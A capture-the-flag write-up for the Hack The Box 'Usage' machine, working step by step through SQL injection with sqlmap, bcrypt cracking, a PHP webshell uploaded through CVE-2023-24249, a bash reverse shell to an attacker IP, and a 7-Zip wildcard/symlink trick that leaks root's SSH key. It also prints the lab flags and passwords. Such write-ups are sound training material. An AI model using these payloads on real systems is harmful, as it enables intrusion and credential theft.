# 🐧 Usage — HTB

![OS](https://img.shields.io/badge/OS-Linux-FCC624?style=flat-square&logo=linux&logoColor=black)
![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen?style=flat-square)
![Platform](https://img.shields.io/badge/HackTheBox-Machine-9FEF00?style=flat-square&logo=hackthebox&logoColor=black)

> **TL;DR** — A **Laravel** blog on port 80 has an `admin` vhost. The public **Forgot Password** form is vulnerable to **SQL injection**, letting sqlmap dump the `admin_users` table from `usage_blog`. The admin's **bcrypt** hash cracks to `whatever1`, unlocking the **laravel-admin** panel (v1.8.18), which is vulnerable to an arbitrary file upload (**CVE-2023-24249**). Uploading a PHP webshell as an "avatar" gives RCE as `dash`, then a reverse shell. `dash`'s `.monitrc` leaks the password for `xander`, who can run `/usr/bin/usage_management` as root. The binary calls **7-Zip** with a `*` wildcard, so the **7z wildcard / symlink** trick (`@id_rsa` + a symlink to `/root/.ssh/id_rsa`) leaks root's private SSH key → **root**.

**Tags:** `vhost enumeration` · `Laravel` · `SQL injection` · `sqlmap` · `bcrypt cracking` · `laravel-admin` · `CVE-2023-24249` · `arbitrary file upload` · `RCE` · `reverse shell` · `password reuse` · `sudo` · `7-Zip wildcard` · `symlink` · `privilege escalation`

---

## 1. How many open TCP ports are listening on Usage?

Start with a full-range service scan:

```bash
nmap -sV -p- 10.129.103.63
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.6 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

SSH and an nginx web app — two open ports.

> **Answer:** `2`

## 2. What domain name is a subdomain of usage.htb that returns a different page than the default redirect to usage.htb?

The site redirects to `usage.htb`, so add it to `/etc/hosts` and fuzz for virtual hosts:

```bash
gobuster vhost -u http://usage.htb \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt \
  --append-domain
```

This returns `admin.usage.htb`. Add it to `/etc/hosts` as well — it serves a distinct admin login page rather than redirecting back.

> **Answer:** `admin.usage.htb`

## 3. What PHP web framework is the website written with?

The framework gives itself away in the session cookie. The browser's storage shows a `laravel_session` cookie (and an `XSRF-TOKEN`):

![laravel_session cookie set by usage.htb, shown in browser storage](image.png)

> **Answer:** `Laravel`

## 4. What is the HTTP POST parameter that is vulnerable to SQL injection?

I walked each form and parameter in turn. The login form is CSRF-protected, so sqlmap needs the token name and URL to refresh it on every request. The injection finally landed in the **Forgot Password** form.

I saved the intercepted request to `request.txt` and ran:

```bash
sqlmap -r request.txt \
  --csrf-token="_token" \
  --csrf-url="http://usage.htb/forget-password" \
  --batch --risk=3 --level=5
```

```
sqlmap identified the following injection point(s) with a total of 831 HTTP(s) requests:
---
Parameter: #1* ((custom) POST)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause (subquery - comment)
    Payload: _token=...&email=' AND 8302=(SELECT (CASE WHEN (8302=8302) THEN 8302 ELSE (SELECT 4350 UNION SELECT 2238) END))-- cmnH

    Type: time-based blind
    Title: MySQL > 5.0.12 AND time-based blind (heavy query)
    Payload: _token=...&email=' AND 3660=(SELECT COUNT(*) FROM INFORMATION_SCHEMA.COLUMNS A, INFORMATION_SCHEMA.COLUMNS B, INFORMATION_SCHEMA.COLUMNS C WHERE 0 XOR 1)-- IryR
```

The injectable parameter is the `email` field.

> **Answer:** `email`

## 5. How many tables are in the usage_blog database?

Enumerate the databases first:

```bash
sqlmap -r request.txt --batch --risk=3 --level=5 --dbs --threads=5
```

```
available databases [3]:
[*] information_schema
[*] performance_schema
[*] usage_blog
```

Then list the tables in `usage_blog`:

```bash
sqlmap -r request.txt --batch --risk=3 --level=5 --threads=5 -D usage_blog --tables
```

```
Database: usage_blog
[15 tables]
+------------------------+
| admin_menu             |
| admin_operation_log    |
| admin_permissions      |
| admin_role_menu        |
| admin_role_permissions |
| admin_role_users       |
| admin_roles            |
| admin_user_permissions |
| admin_users            |
| blog                   |
| failed_jobs            |
| migrations             |
| password_reset_tokens  |
| personal_access_tokens |
| users                  |
+------------------------+
```

> **Answer:** `15`

## 6. What is the admin user's password to the admin website?

Dump the `admin_users` table:

```bash
sqlmap -r request.txt --batch --risk=3 --level=5 --threads=5 \
  -D usage_blog -T admin_users --dump
```

```
Database: usage_blog
Table: admin_users
[1 entry]
+----+---------------+----------+--------------------------------------------------------------+
| id | name          | username | password                                                     |
+----+---------------+----------+--------------------------------------------------------------+
| 1  | Administrator | admin    | $2y$10$ohq2kLpBH/ri.P5wR0P3UOmc24Ydvl9DA9H1S6ooOMgH5xVfUPrL2 |
+----+---------------+----------+--------------------------------------------------------------+
```

The `$2y$` prefix marks this as a **bcrypt** hash. Crack it with John:

```bash
john --format=bcrypt --wordlist=rockyou.txt hash.txt
```

It falls almost instantly:

```
whatever1        (?)
```

> **Answer:** `whatever1`

## 7. What PHP package is responsible for the admin panel?

Logging into `admin.usage.htb` with `admin:whatever1` lands on a dashboard that lists the app's dependencies. The admin panel is built on **encore/laravel-admin** (v1.8.18):

![Dashboard listing dependencies, including encore/laravel-admin 1.8.18](image-1.png)

> **Answer:** `laravel-admin`

## 8. What is the 2023 CVE ID for an arbitrary file upload vulnerability that leads to remote code execution in this version of Laravel-Admin?

A quick search for the version turns up a known arbitrary file upload bug.

> **Answer:** `CVE-2023-24249`

## 9. What user is the webserver running as on Usage?

CVE-2023-24249 is an **avatar upload** bypass: the file-type check is client-side only, so intercepting the request lets us upload a PHP file instead of an image. The injection point is the avatar field on the user-settings page:

![User setting page with the avatar upload field](image-3.png)

Create a webshell locally, naming it with an image extension to pass the UI check:

```bash
echo '<?php system($_GET["cmd"]); ?>' > shell.png
```

Then intercept the update request in Burp and rewrite the avatar part — change the filename to `.php` so the PHP file is written with a `.php` extension server-side:

![Burp request with the avatar filename changed to .php and the PHP shell as its body](image-4.png)

The file lands at `http://admin.usage.htb/uploads/images/shell.php`:

![Response confirming the uploaded shell.php under /uploads/images/](image-5.png)

> **Tip:** the panel clears avatar uploads shortly after they appear, so navigate away quickly after uploading — the file stays on disk even once the preview is gone.

Now the webshell runs commands. `id` confirms the service account:

```
http://admin.usage.htb/uploads/images/shell.php?cmd=id
```

![Webshell output: uid=1000(dash) gid=1000(dash) groups=1000(dash)](image-6.png)

> **Answer:** `dash`

## 10. Submit the flag located in the dash user's home directory.

Upgrade the webshell to a reverse shell. Start a listener:

```bash
nc -lvnp 4444
```

URL-encode the classic bash reverse shell and pass it through `cmd`:

```bash
bash -c 'bash -i >& /dev/tcp/10.10.14.229/4444 0>&1'
```

```
http://admin.usage.htb/uploads/images/shell.php?cmd=%62%61%73%68%20%2d%63%20%27%62%61%73%68%20%2d%69%20%3e%26%20%2f%64%65%76%2f%74%63%70%2f%31%30%2e%31%30%2e%31%34%2e%32%32%39%2f%34%34%34%34%20%30%3e%26%31%27
```

Catch the shell and stabilise it:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
# Enter, Enter
export TERM=xterm
```

Then read the user flag from `dash`'s home:

```bash
cat /home/dash/user.txt
```

> **Answer:** `542c198a35c0d00637264ee1f80660ad`

## 11. What is the xander user's password on Usage?

`dash`'s home contains a Monit config, `.monitrc`, which stores a web-access credential in cleartext:

```bash
cat ~/.monitrc
```

```
#Enable Web Access
set httpd port 2812
     use address 127.0.0.1
     allow admin:3nc0d3d_pa$$w0rd
```

That password is reused for `xander`.

> **Answer:** `3nc0d3d_pa$$w0rd`

## 12. What is the full path of the file that xander can run as any user without a password on Usage?

Log in over SSH as `xander` (using the reused password) and check sudo rights:

```bash
sudo -l
```

```
User xander may run the following commands on usage:
    (ALL : ALL) NOPASSWD: /usr/bin/usage_management
```

> **Answer:** `/usr/bin/usage_management`

## 13. Which option in usage_management invokes 7Zip?

Running the binary offers three options; the first, **Project Backup**, immediately shells out to 7-Zip:

```bash
sudo /usr/bin/usage_management
```

```
Choose an option:
1. Project Backup
2. Backup MySQL data
3. Reset admin password
Enter your choice (1/2/3): 1

7-Zip (a) [64] 16.02 : Copyright (c) 1999-2016 Igor Pavlov : 2016-05-21
...
Creating archive: /var/backups/project.zip
```

> **Answer:** `1` (Project Backup)

## 14. What is the full command line for 7Zip when it is invoked by usage_management?

`cat` on the binary is noise, but `strings` reveals the invoked command:

```bash
strings /usr/bin/usage_management | grep 7za
```

```
/usr/bin/7za a /var/backups/project.zip -tzip -snl -mmt -- *
```

The trailing `*` wildcard (run from `/var/www/html`) is the weakness.

> **Answer:** `/usr/bin/7za a /var/backups/project.zip -tzip -snl -mmt -- *`

## 15. What is the full path to the root user's private SSH key?

The 7z trick reads an arbitrary file and dumps its contents as an error, so target root's SSH private key.

> **Answer:** `/root/.ssh/id_rsa`

## 16. Submit the flag located in the root user's home directory.

7-Zip treats a filename beginning with `@` as a **list file** (read file paths from it). Because the backup runs as root over `*` in `/var/www/html`, I plant:

- a symlink `id_rsa` → `/root/.ssh/id_rsa`
- an empty file `@id_rsa`, so 7z tries to read `id_rsa` as a list file and leaks its contents

```bash
cd /var/www/html
ln -s /root/.ssh/id_rsa id_rsa
touch @id_rsa
sudo /usr/bin/usage_management   # choose option 1
```

7-Zip spills the key as "No more files" errors:

```
-----BEGIN OPENSSH PRIVATE KEY----- : No more files
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW : No more files
QyNTUxOQAAACC20mOr6LAHUMxon+edz07Q7B9rH01mXhQyxpqjIa6g3QAAAJAfwyJCH8Mi : No more files
...
-----END OPENSSH PRIVATE KEY----- : No more files
```

Strip the ` : No more files` suffix from each line, save the cleaned key locally, fix its permissions and SSH in as root:

```bash
chmod 600 id_rsa
ssh -i id_rsa root@10.129.103.87
cat /root/root.txt
```

> **Answer:** `2eafbb564d0abe11ac99d9e4b24d5916`

---

## 🏁 Flags

| Flag | Value |
|---|---|
| **User** (`/home/dash/user.txt`) | `542c198a35c0d00637264ee1f80660ad` |
| **Root** (`/root/root.txt`) | `2eafbb564d0abe11ac99d9e4b24d5916` |
